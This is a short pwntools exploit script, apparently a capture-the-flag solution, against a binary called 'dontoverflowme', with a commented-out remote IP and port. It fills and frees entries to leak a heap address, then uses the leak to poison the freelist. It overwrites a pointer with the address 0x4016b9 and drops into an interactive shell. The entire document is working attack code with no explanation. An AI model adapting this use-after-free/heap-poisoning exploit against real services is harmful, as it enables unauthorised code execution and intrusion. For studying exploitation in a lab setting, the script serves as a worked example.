from pwn import *

#p = remote('13.54.28.218', 8001)
p = process("./dontoverflowme")
p.sendline(b'A')
p.sendline(b'0')
p.sendline(b'bob')
p.sendline(b'A')
p.sendline(b'1')
p.sendline(b'ana')
p.sendline(b'A')
p.sendline(b'2')
p.sendline(b'john')

p.sendline(b'B')
p.sendline(b'2')
p.sendline(b'B')
p.sendline(b'1')
p.sendline(b'B')
p.sendline(b'0')

p.sendline(b'D')
p.sendline(b'1')
p.recvuntil('Clone ID: 1\nName: ', drop = True)
address = p.recvuntil('\n', drop = True)
#address = p64(u64(address))
print(address)
print(hex(u32(address)))

p.sendline(b'C')
p.sendline(b'1') #0 is green, 1 is blue
payload = p64(u32(address)-40)
p.sendline(payload)
print(payload)
p.sendline(payload)

p.sendline(b'A')
p.sendline(b'0')
p.sendline(b'bob')

#blue (bottom) gets allocated first, deleted last
p.sendline(b'A')
p.sendline(b'1')
p.sendline(b'ana')

p.sendline(b'A')
p.sendline(b'2')
p.sendline(b'ana')

p.sendline(b'C')
p.sendline(b'1')
p.sendline(p64(0x4016b9))
p.sendline(p64(0x4016b9))

p.interactive()
